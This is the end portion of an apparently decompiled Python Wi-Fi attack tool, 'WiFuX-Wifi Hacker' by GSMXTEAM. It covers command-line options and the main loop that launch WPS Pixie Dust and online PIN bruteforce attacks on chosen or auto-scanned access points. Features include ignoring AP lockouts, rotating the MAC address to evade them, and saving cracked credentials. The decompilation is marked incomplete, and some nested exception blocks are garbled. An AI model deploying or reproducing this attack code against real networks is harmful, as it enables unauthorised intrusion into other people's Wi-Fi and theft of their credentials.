        if result.get('timestamp'):
            print(f'  Time  : {result['timestamp']}')
    print(f'{green}{'============================================================'}{reset}\n')

def ifaceUp(iface, down=False):
    if down:
        action = 'down'
    else:
        action = 'up'
    cmd = 'ip link set {} {}'.format(iface, action)
    res = subprocess.run(cmd, shell=True, stdout=sys.stdout, stderr=sys.stdout)
    if res.returncode == 0:
        return True
    return False

def die(msg):
    sys.stderr.write(msg + '\n')
    sys.exit(1)

def usage():
    return _localize("\nWiFuX-Wifi Hacker By GSMXTEAM (Updated v3.5).\n\n%(prog)s <arguments>\n\nRequired arguments:\n    -i, --interface=<wlan0>  : Name of the interface to use\n\nOptional arguments:\n    -b, --bssid=<mac>        : BSSID of the target AP\n    -p, --pin=<wps pin>      : Use the specified pin (arbitrary string or 4/8 digit pin)\n    -K, --pixie-dust         : Run Pixie Dust attack\n    -B, --bruteforce         : Run online bruteforce attack\n    --pbc, --push-button-connect : Run WPS push button connection\n\nAdvanced arguments:\n    -d, --delay=<n>          : Set the delay between pin attempts [0]\n    -t, --timeout=<n>        : WPS response timeout in seconds [10]\n    --lock-delay=<n>         : Wait time after AP locks WPS [60]\n    -g, --max-attempts=<n>   : Max PIN attempts before stopping [0 = unlimited]\n    -L, --ignore-locks       : Ignore AP WPS lock announcements\n    -M, --mac-changer        : Change MAC address on each bruteforce attempt\n    -F, --pixie-force        : Run Pixiewps with --force option (bruteforce full range)\n    -X, --show-pixie-cmd     : Always print Pixiewps command\n    --vuln-list=<filename>   : Use custom file with vulnerable devices list ['vulnwsc.txt']\n    --iface-down             : Down network interface when the work is finished\n    -l, --loop               : Run in a loop\n    -r, --reverse-scan       : Reverse order of networks in the list of networks\n    --mtk-wifi               : Activate MediaTek Wi-Fi interface driver on startup\n    -v, --verbose            : Verbose output\n    --html-report            : Generate HTML report in reports/ after successful crack\n    --handle-rfkill          : Automatically unblock WiFi rfkill on startup\n    --fail-wait=<n>          : Sleep N seconds after 10 consecutive failures [0]\n    --recurring-delay=<x:y> : Sleep Y seconds every X attempts (e.g. 10:5)\n    --no-colors              : Disable colored terminal output\n    --dts, --dont-touch-settings : Do not modify Android WiFi settings (Termux safe)\n    -T, --m57-timeout=<sec>  : M5/M7 response timeout in seconds [0.40]\n    --json-output=<file>     : Append cracked credentials to JSON file\n    --csv-output=<file>      : Append cracked credentials to CSV file\n    --log-file=<file>        : Log all activity to file\n    --list-sessions          : List all saved bruteforce sessions\n    --resume-session=<bssid> : Resume bruteforce for specific BSSID\n    --auto-vuln-list         : Auto-add cracked APs to vuln list (vulnwsc.txt)\n\nNote: Credentials are saved automatically on success (no flag needed).\n\nExample:\n    %(prog)s -i wlan0 -b 00:90:4C:C1:AC:21 -K\n    %(prog)s -i wlan0 -B -M --lock-delay 90\n    %(prog)s -i wlan0 -B -g 500 --timeout 15\n    %(prog)s -i wlan0 -b AA:BB:CC:DD:EE:FF -K -w\n    %(prog)s --pixie-list\n    %(prog)s --list-all-models\n    %(prog)s -i wlan0 -B --pin-algo pin_generation\n    %(prog)s -i wlan0 -b AA:BB:CC:DD:EE:FF -K --check-vuln\n    %(prog)s -i wlan0 --signal-analysis -B\n    %(prog)s -i wlan0 -B --detect-weak-algo\n    %(prog)s -i wlan0 -K --html-report --report-format json --detailed-report\n")

if __name__ == '__main__':
    import argparse
    class WiFuXParser(argparse.ArgumentParser):
        def error(self, message):
            _print_banner()
            _print_chart()
            print(f'\x1b[1;31m╔══════════════════════════════════════════════════╗\n║              ⚠  ARGUMENT ERROR                   ║\n╚══════════════════════════════════════════════════╝\x1b[0m\n\n\x1b[1;33m  Error   :\x1b[0m \x1b[1;37m{message}\x1b[0m\n\n\x1b[1;32m  Fix     :\x1b[0m Interface name is required!\n\n\x1b[1;36m  Usage   :\x1b[0m\n    \x1b[1;32mpython main.py -i wlan0\x1b[0m\n    \x1b[1;32mpython main.py -i wlan0 -K\x1b[0m          ← Pixie Dust attack\n    \x1b[1;32mpython main.py -i wlan0 -B\x1b[0m          ← Bruteforce attack\n    \x1b[1;32mpython main.py -i wlan0 -b AA:BB:CC:DD:EE:FF -K\x1b[0m\n\n\x1b[1;33m  Find your interface:\x1b[0m\n    \x1b[1;37mip link show\x1b[0m  or  \x1b[1;37miwconfig\x1b[0m\n\n\x1b[1;35m  Need help?\x1b[0m\n    \x1b[1;32mwifux help\x1b[0m              ← Full guide\n    \x1b[1;32mpython main.py -h\x1b[0m       ← All arguments\n\n\x1b[1;34m━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\x1b[0m\n\x1b[1;35m  ★ Stay With GSMXTEAM\x1b[0m\n\x1b[1;34m━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\x1b[0m\n')
            sys.exit(2)


    _pre = sys.argv[1:]
    for _i, _a in enumerate(_pre):
        if _a == '--lang' and _i + 1 < len(_pre) and _pre[_i + 1] in ('id', 'en'):
            set_lang(_pre[_i + 1])
        elif _a.startswith('--lang=') and _a.split('=', 1)[1] in ('id', 'en'):
            set_lang(_a.split('=', 1)[1])
    parser = WiFuXParser(description=tr('WiFuX - Alat Audit WPS oleh GSMXTEAM (v3.5).', 'WiFuX-Wifi Hacker By GSMXTEAM (Updated v3.5).'), epilog=tr('Contoh: %(prog)s -i wlan0 -b 00:90:4C:C1:AC:21 -K', 'Example: %(prog)s -i wlan0 -b 00:90:4C:C1:AC:21 -K'))
    parser.add_argument('--lang', type=str, choices=['id', 'en'], default=None, help=tr('Bahasa / Language: id atau en', 'Bahasa / Language: id atau en'))
    parser.add_argument('-i', '--interface', type=_valid_iface, required=True, help=tr('Nama interface yang dipakai', 'Name of the interface to use'))
    parser.add_argument('-b', '--bssid', type=_valid_bssid, help=tr('BSSID AP target', 'BSSID of the target AP'))
    parser.add_argument('-p', '--pin', type=str, help=tr('Pakai PIN tertentu (string bebas atau PIN 4/8 digit)', 'Use the specified pin (arbitrary string or 4/8 digit pin)'))
    parser.add_argument('-K', '--pixie-dust', action='store_true', help=tr('Jalankan serangan Pixie Dust', 'Run Pixie Dust attack'))
    parser.add_argument('-F', '--pixie-force', action='store_true', help=tr('Jalankan Pixiewps dengan --force (bruteforce rentang penuh)', 'Run Pixiewps with --force option (bruteforce full range)'))
    parser.add_argument('-X', '--show-pixie-cmd', action='store_true', help=tr('Selalu tampilkan perintah Pixiewps', 'Always print Pixiewps command'))
    parser.add_argument('-B', '--bruteforce', action='store_true', help=tr('Jalankan serangan bruteforce online', 'Run online bruteforce attack'))
    parser.add_argument('--pbc', '--push-button-connect', action='store_true', help=tr('Jalankan koneksi tombol WPS', 'Run WPS push button connection'))
    parser.add_argument('-d', '--delay', type=float, help=tr('Atur jeda antar percobaan PIN', 'Set the delay between pin attempts'))
    parser.add_argument('--fail-wait', type=int, default=0, help=tr('Tidur N detik setelah 10 kegagalan berturut-turut [0]', 'Sleep N seconds after 10 consecutive failures [0]'))
    parser.add_argument('--recurring-delay', type=str, default=None, metavar='X:Y', help=tr('Tidur Y detik tiap X percobaan (mis. 10:5)', 'Sleep Y seconds every X attempts (e.g. 10:5)'))
    parser.add_argument('--iface-down', action='store_true', help=tr('Matikan interface jaringan setelah selesai', 'Down network interface when the work is finished'))
    parser.add_argument('--vuln-list', type=str, default=os.path.dirname(os.path.abspath(sys.argv[0])) + '/vulnwsc.txt', help=tr('Pakai file daftar perangkat rentan sendiri', 'Use custom file with vulnerable devices list'))
    parser.add_argument('-l', '--loop', action='store_true', help=tr('Jalankan berulang (loop)', 'Run in a loop'))
    parser.add_argument('-r', '--reverse-scan', action='store_true', help=tr('Balik urutan jaringan di daftar', 'Reverse order of networks in the list of networks'))
    parser.add_argument('--mtk-wifi', action='store_true', help=tr('Aktifkan driver interface Wi-Fi MediaTek', 'Activate MediaTek Wi-Fi interface driver'))
    parser.add_argument('-v', '--verbose', action='store_true', help=tr('Output detail (verbose)', 'Verbose output'))
    parser.add_argument('--html-report', action='store_true', help=tr('Buat laporan HTML setelah berhasil', 'Generate HTML report after successful crack'))
    parser.add_argument('--handle-rfkill', action='store_true', help=tr('Tangani rfkill otomatis saat mulai', 'Auto handle rfkill on startup'))
    parser.add_argument('--auto-vuln-list', action='store_true', help=tr('Tambah AP terbuka otomatis ke daftar rentan (vulnwsc.txt) — scan berikutnya highlight hijau ', 'Auto-add cracked APs to vuln list (vulnwsc.txt) — next scan  green highlight '))
    parser.add_argument('-t', '--timeout', type=int, default=10, metavar='SEC', help=tr('Timeout respons WPS dalam detik [10]', 'WPS response timeout in seconds [10]'))
    parser.add_argument('--lock-delay', type=int, default=60, metavar='SEC', help=tr('Waktu tunggu (detik) setelah AP mengunci WPS [60]', 'Wait time (seconds) after AP locks WPS [60]'))
    parser.add_argument('-g', '--max-attempts', type=int, default=0, metavar='NUM', help=tr('Maks percobaan PIN sebelum berhenti [0 = tanpa batas]', 'Max PIN attempts before stopping [0 = unlimited]'))
    parser.add_argument('-L', '--ignore-locks', action='store_true', help=tr('Abaikan pengumuman kunci WPS AP dan lanjut menyerang', 'Ignore AP WPS lock announcements and keep attacking'))
    parser.add_argument('-M', '--mac-changer', action='store_true', help=tr('Ganti alamat MAC (oktet terakhir) tiap percobaan bruteforce', 'Change MAC address (last octet) on each bruteforce attempt'))
    parser.add_argument('--no-colors', action='store_true', help=tr('Matikan output berwarna (berguna untuk file log / pipe)', 'Disable colored terminal output (useful for log files / pipes)'))
    parser.add_argument('--dts', '--dont-touch-settings', action='store_true', dest='dont_touch_settings', help=tr('Jangan ubah pengaturan WiFi Android (berguna untuk Termux)', 'Do not modify Android WiFi settings (useful for Termux)'))
    parser.add_argument('-T', '--m57-timeout', type=float, default=0.4, metavar='SEC', help=tr('Timeout respons M5/M7 dalam detik [0.40] — sesuaikan untuk AP lambat', 'M5/M7 response timeout in seconds [0.40] — fine-tune for slow APs'))
    parser.add_argument('--json-output', type=str, default=None, metavar='FILE.json', help=tr('Tambahkan kredensial terbuka ke file JSON saat berhasil', 'Append cracked credentials to JSON file on success'))
    parser.add_argument('--csv-output', type=str, default=None, metavar='FILE.csv', help=tr('Tambahkan kredensial terbuka ke file CSV saat berhasil', 'Append cracked credentials to CSV file on success'))
    parser.add_argument('--log-file', type=str, default=None, metavar='FILE.log', help=tr('Catat semua aktivitas dan kejadian ke file', 'Log all activity and events to file'))
    parser.add_argument('--list-sessions', action='store_true', help=tr('Tampilkan semua sesi bruteforce tersimpan dengan progres', 'List all saved bruteforce sessions with progress'))
    parser.add_argument('--resume-session', type=str, default=None, metavar='BSSID', help=tr('Lanjutkan sesi bruteforce untuk BSSID tertentu', 'Resume bruteforce session for specific BSSID'))
    parser.add_argument('--detect-weak-algo', action='store_true', help=tr('Setelah scan: tandai jaringan dengan algoritma WPS lemah (chipset Realtek/Broadcom/Atheros/MediaTek)', 'After scan: highlight networks using weak WPS algorithms (Realtek/Broadcom/Atheros/MediaTek chipsets)'))
    parser.add_argument('--signal-analysis', action='store_true', help=tr('Jalankan analisis sinyal iwlist (5 scan) dan tampilkan rata-rata/min/maks dBm + stabilitas per AP sebelum menyerang', 'Run iwlist signal analysis (5 scans) and show per-AP avg/min/max dBm + stability before attacking'))
    parser.add_argument('--check-vuln', action='store_true', help=tr('Sebelum menyerang: tampilkan laporan kerentanan detail BSSID target (Pixie Dust, WPS Lemah, daftar rentan, chipset)', 'Before attack: show detailed vulnerability report for the target BSSID (Pixie Dust, Weak WPS, vuln list, chipset)'))
    parser.add_argument('--report-format', type=str, default='html', choices=['html', 'txt', 'csv', 'json'], metavar='FORMAT', help=tr('Format laporan: html (bawaan), txt, csv, json — dipakai dengan flag --html-report', 'Report output format: html (default), txt, csv, json — used with --html-report flag'))
    parser.add_argument('--detailed-report', action='store_true', help=tr('Sertakan detail ekstra di laporan (sumber, sinyal, kanal) — bekerja dengan --report-format', 'Include extra detail in reports (source, signal, channel) — works with --report-format'))
    parser.add_argument('--pin-algo', type=str, default=None, metavar='ALGO', help=tr('Algoritma pembuatan PIN WPS (mis. pin24, pinASUS)', 'WPS PIN generation algorithm to use (e.g. pin24, pinASUS)'))
    parser.add_argument('--write-legacy', action='store_true', help=tr('Tulis juga format lama stored.txt / stored.csv saat berhasil', 'Also write legacy stored.txt / stored.csv format on crack'))
    parser.add_argument('--pixie-list', action='store_true', help=tr('Tampilkan semua router rentan Pixie Dust di database lalu keluar', 'List all Pixie Dust vulnerable routers in database and exit'))
    parser.add_argument('--auto', action='store_true', help=tr('Scanner Area Sekali Jalan: scan semua jaringan WPS dan coba masing-masing sekali (Pixie Dust → PIN bawaan → PIN saran). BSSID yang sudah dicoba dilewati otomatis.', 'One-Pass Area Scanner: scan all WPS networks and try each once (Pixie Dust → default PINs → suggested PINs). Already-attacked BSSIDs are skipped automatically.'))
    parser.add_argument('--auto-timeout', type=int, default=30, metavar='SEC', help=tr('Timeout Pixie Dust per jaringan mode --auto [30]', 'Pixie Dust timeout per network in --auto mode [30]'))
    parser.add_argument('--auto-pin-timeout', type=int, default=15, metavar='SEC', help=tr('Timeout per percobaan PIN mode --auto [15]', 'Timeout per PIN attempt in --auto mode [15]'))
    parser.add_argument('--auto-reset', action='store_true', help=tr('Hapus riwayat --auto supaya semua jaringan dicoba lagi', 'Clear --auto attacked history so all networks get tried again'))
    parser.add_argument('--auto-signal', type=int, default=-85, metavar='DBM', help=tr('Lewati jaringan lebih lemah dari dBm ini mode --auto [bawaan: -85]', 'Skip networks weaker than this dBm in --auto mode [default: -85]'))
    parser.add_argument('--passive-audit', action='store_true', help=tr('Audit pasif: scan saja, skor kerentanan WPS tiap jaringan, tanpa serangan', 'Passive audit: scan only, score WPS vulnerability per network, no attack'))
    parser.add_argument('--list-all-models', action='store_true', help=tr('Tampilkan semua model/vendor router di database lalu keluar', 'List all router models/vendors in database and exit'))
    _argv = sys.argv[1:]
    if '--lang' in _argv:
        _i = _argv.index('--lang')
        if _i + 1 < len(_argv) and _argv[_i + 1] in ('id', 'en'):
            set_lang(_argv[_i + 1])
    if len(sys.argv) == 1 or (len(_argv) == 2 and _argv[0] == '--lang'):
        if not _require_license():
            sys.exit(0)
        menu = WiFuXMenu()
        menu.run()
        sys.exit(0)
    args = parser.parse_args()
    if not _require_license():
        sys.exit(0)
    if getattr(args, 'lang', None):
        set_lang(args.lang)
    if args.list_sessions:
        sessions_dir = str(pathlib.Path.home()) + '/.WiFuX/sessions/'
        StorageManager(sessions_dir).list_sessions()
        sys.exit(0)
    if args.pixie_list:
        RouterModels().list_pixie_dust_routers()
        sys.exit(0)
    if args.list_all_models:
        db = RouterModels()
        print(f'\n{cyan}┌─[ WiFuX ]─•─[ Router Database ]────────────────────┐{reset}')
        for i, (vendor, vinfo) in enumerate(db.MODELS.items(), 1):
            px = f'{green}Pixie✔{reset}' if vinfo.get('pixie_dust') else f'{red}Pixie✗{reset}'
            wk = f'{yellow}WeakWPS{reset}' if vinfo.get('weak_wps') else '       '
            cnt = len(vinfo.get('models', []))
            print(f'{cyan}│{reset}  {str(i):<3} {yellow}{vendor:<25}{reset} {px}  {wk}  ({cnt:>2} models)')
        print(f'{cyan}└─[ Stay With GSMXTEAM ]──────────────────────────────────┘{reset}')
        print(f'{iinfo} Total: {len(db.MODELS)} vendors in database\n')
        sys.exit(0)
    if args.no_colors:
        import builtins
        for _v in ('red', 'green', 'yellow', 'blue', 'magenta', 'cyan', 'light_gray', 'white', 'reset'):
            globals()[_v] = ''
        globals()['ok'] = '[+]'
        globals()['err'] = '[-]'
        globals()['warn'] = '[!]'
        globals()['info'] = '[*]'
        globals()['ask'] = '[?]'
        globals()['iinfo'] = '[i]'
        globals()['p_ok'] = '[P]'
    _print_banner()

    if getattr(args, 'passive_audit', False):
        if os.getuid() != 0:
            die('Run it as root')
        if not ifaceUp(args.interface):
            die('Unable to up interface "{}"'.format(args.interface))
        try:
            with open(args.vuln_list, 'r', encoding='utf-8') as _f:
                _vuln_entries = _f.read().splitlines()
        except Exception:
            _vuln_entries = []
        _scanner = WiFiScanner(args.interface, _vuln_entries, reverse_scan=args.reverse_scan)
        _networks = _scanner.iw_scanner(print_list=False)
        print(f'{cyan}┌─[ WiFuX ]─•─[ ' + tr('Audit Pasif WPS (tanpa serangan)', 'Passive WPS Audit (no attack)') + ' ]┐' + reset)
        if not _networks:
            print(f'{cyan}│{reset}  {warn} ' + tr('Tidak ada jaringan WPS ditemukan!', 'No WPS networks found!'))
        for _n, _net in sorted(_networks.items()):
            _score, _label = passive_score(_net, _vuln_entries)
            _locked = tr('terkunci', 'locked') if _net.get('WPS locked') else tr('tidak terkunci', 'unlocked')
            print(f"{cyan}│{reset}  {yellow}#{_n}{reset} {white}{_net.get('ESSID', 'N/A')}{reset} | {cyan}{_net.get('BSSID', 'N/A')}{reset}")
            print(f"{cyan}│{reset}    " + tr('Skor', 'Score') + f": {green}{_score}/100 ({_label}){reset} | WPS: {_locked} | " + tr('Sinyal', 'Signal') + f": {_net.get('Level', 'N/A')} dBm | {_net.get('Model', '')} {_net.get('Device name', '')}")
        print(f'{cyan}└─[ Stay With GSMXTEAM ]──────────────────────────────────┘{reset}')
        sys.exit(0)
    if args.auto or args.auto_reset:
        if sys.hexversion < 3170544:
            die('The program requires Python 3.6 and above')
        if os.getuid() != 0:
            die('Run it as root')
        if not ifaceUp(args.interface):
            die('Unable to up interface "{}"'.format(args.interface))
        if RFKill.is_blocked():
            print(f'{warn} WiFi is rfkill blocked — attempting to unblock…')
            RFKill.unblock()
            time.sleep(1)
        scanner = OnePassScanner(interface=args.interface, pixie_timeout=args.auto_timeout, pin_timeout=args.auto_pin_timeout, vuln_list_file=args.vuln_list, verbose=args.verbose, signal_threshold=args.auto_signal)
        if args.auto_reset:
            scanner.reset_attacked()
            if not args.auto:
                sys.exit(0)
        try:
            scanner.run()
        except (KeyboardInterrupt, EOFError):
            print(f'\n{warn} {tr('Dibatalkan. Stay With GSMXTEAM!', 'Aborted. Stay With GSMXTEAM!')}\n')
        if args.iface_down:
            ifaceUp(args.interface, down=True)
        sys.exit(0)
    recurring_delay = None
    if args.recurring_delay:
        try:
            x, y = args.recurring_delay.split(':')
            recurring_delay = int(x), int(y)
        except Exception:
            die('Invalid --recurring-delay format. Use X:Y (e.g. 10:5)')
    if sys.hexversion < 3170544:
        die('The program requires Python 3.6 and above')
    if os.getuid() != 0:
        die('Run it as root')
    if args.mtk_wifi:
        wmtWifi_device = Path('/dev/wmtWifi')
        if not wmtWifi_device.is_char_device():
            die('Unable to activate MediaTek Wi-Fi interface device (--mtk-wifi): /dev/wmtWifi does not exist or it is not a character device')
        wmtWifi_device.chmod(420)
        wmtWifi_device.write_text('1')
    if not ifaceUp(args.interface):
        die('Unable to up interface "{}"'.format(args.interface))
    if RFKill.is_blocked():
        print(f'{warn} WiFi is rfkill blocked — attempting to unblock…')
        RFKill.unblock()
        time.sleep(1)
    elif args.handle_rfkill:
        RFKill.unblock()
    android_network = None
    if args.signal_analysis:
        print(f'{info} Running signal pattern analysis on {args.interface}…')
        recon = AdvancedNetworkRecon(args.interface)
        recon.analyze_signal_strength(scan_count=5, interval=2)
        print(f'{info} Signal analysis done. Continuing to attack…\n')
    while True:
        try:
            if args.pbc:
                companion = Companion(args.interface, print_debug=args.verbose, loop=args.loop)
                companion.timeout = args.timeout
                companion.m57_timeout = args.m57_timeout
                companion.lock_delay = args.lock_delay
                companion.max_attempts = args.max_attempts
                companion.ignore_locks = args.ignore_locks
                companion.mac_changer = args.mac_changer
                companion.json_output = args.json_output
                companion.csv_output = args.csv_output
                companion.log_file = args.log_file
                companion.vuln_list_file = args.vuln_list
                companion.add_to_vuln_list = args.auto_vuln_list
                companion.write_legacy = args.write_legacy
                companion.pin_algo = args.pin_algo
                companion.check_vuln = args.check_vuln
                companion.single_connection(pbc_mode=True)
            else:
                try:
                    with open(args.vuln_list, 'r', encoding='utf-8') as file:
                        vuln_list = file.read().splitlines()
                except FileNotFoundError:
                    vuln_list = []
                if not args.bssid:
                    scanner = WiFiScanner(args.interface, vuln_list, reverse_scan=args.reverse_scan)
                    if not args.loop:
                        print(f"{info} " + tr('BSSID tidak ditentukan (--bssid) — memindai jaringan yang tersedia', 'BSSID not specified (--bssid) — scanning for available networks'))
                    args.bssid = scanner.prompt_network()
                if args.bssid:
                    companion = Companion(args.interface, print_debug=args.verbose, loop=args.loop)
                    companion.timeout = args.timeout
                    companion.m57_timeout = args.m57_timeout
                    companion.lock_delay = args.lock_delay
                    companion.max_attempts = args.max_attempts
                    companion.ignore_locks = args.ignore_locks
                    companion.mac_changer = args.mac_changer
                    companion.json_output = args.json_output
                    companion.csv_output = args.csv_output
                    companion.log_file = args.log_file
                    companion.vuln_list_file = args.vuln_list
                    companion.add_to_vuln_list = args.auto_vuln_list
                    companion.write_legacy = args.write_legacy
                    companion.pin_algo = args.pin_algo
                    companion.check_vuln = args.check_vuln
                    if getattr(args, 'bruteforce', False):
                        companion.smart_bruteforce(args.bssid, args.pin, args.delay or None)
                    elif getattr(args, 'pixie_dust', False):
                        companion.single_connection(args.bssid, pin=args.pin, pixiemode=True, showpixiecmd=args.show_pixie_cmd, pixieforce=args.pixie_force)
                    elif args.pin:
                        companion.single_connection(args.bssid, pin=args.pin, pixiemode=False)
                    else:
                        companion.single_connection(args.bssid, pin=None, pixiemode=True, showpixiecmd=args.show_pixie_cmd, pixieforce=args.pixie_force)
        except (KeyboardInterrupt, EOFError):
            print(f'\n{warn} {tr('Dibatalkan. Stay With GSMXTEAM!', 'Aborted. Stay With GSMXTEAM!')}\n')
            break
        except Exception:
            if android_network and isAndroid():
                if not args.dont_touch_settings:
                    android_network.enableWifi()
        if not args.loop:
            if android_network:
                if isAndroid():
                    if not args.dont_touch_settings:
                        android_network.enableWifi()
            break
        try:
            try:
                try:
                    args.bssid = None
                except (KeyboardInterrupt, EOFError):
                    if args.loop:
                        if input('\n[\x1b[1;33m?\x1b[1;37m] Exit the script (otherwise continue to AP scan)? [N/y] ').lower() == 'y':
                            print(f'\n{warn} {tr('Dibatalkan. Stay With GSMXTEAM!', 'Aborted. Stay With GSMXTEAM!')}\n')
            except (KeyboardInterrupt, EOFError):
                if args.loop:
                    if input('\n[\x1b[1;33m?\x1b[1;37m] Exit the script (otherwise continue to AP scan)? [N/y] ').lower() == 'y':
                        print(f'\n{warn} {tr('Dibatalkan. Stay With GSMXTEAM!', 'Aborted. Stay With GSMXTEAM!')}\n')
        except (KeyboardInterrupt, EOFError):
            print(f'\n{warn} {tr('Dibatalkan. Stay With GSMXTEAM!', 'Aborted. Stay With GSMXTEAM!')}\n')
            break
        except Exception:
            if android_network and isAndroid():
                if not args.dont_touch_settings:
                    android_network.enableWifi()
        finally:
            if android_network:
                if isAndroid():
                    if not args.dont_touch_settings:
                        android_network.enableWifi()
    if args.iface_down:
        ifaceUp(args.interface, down=True)
    if args.mtk_wifi:
        wmtWifi_device.write_text('0')
    if args.html_report:
        try:
            reports_dir = os.path.dirname(os.path.abspath(sys.argv[0])) + '/reports/'
            sessions_dir = str(pathlib.Path.home()) + '/.WiFuX/sessions/'
            storage = StorageManager(sessions_dir)
            cracked_list = list(storage.cracked_networks.values())
            if not cracked_list:
                print(f'{warn} No cracked networks to report')
            else:
                argen = AdvancedReportGenerator(reports_dir)
                fmt = getattr(args, 'report_format', 'html')
                detail = getattr(args, 'detailed_report', False)
                if fmt == 'html':
                    argen.generate_from_storage(storage)
                elif fmt == 'txt':
                    argen.generate_txt(cracked_list, detailed=detail)
                elif fmt == 'csv':
                    argen.generate_csv_report(cracked_list, detailed=detail)
                elif fmt == 'json':
                    argen.generate_json_report(cracked_list, detailed=detail)
                else:
                    argen.generate_from_storage(storage)
        except Exception as e:
            print(f'{err} Report error: {e}')
# WARNING: Decompyle incomplete
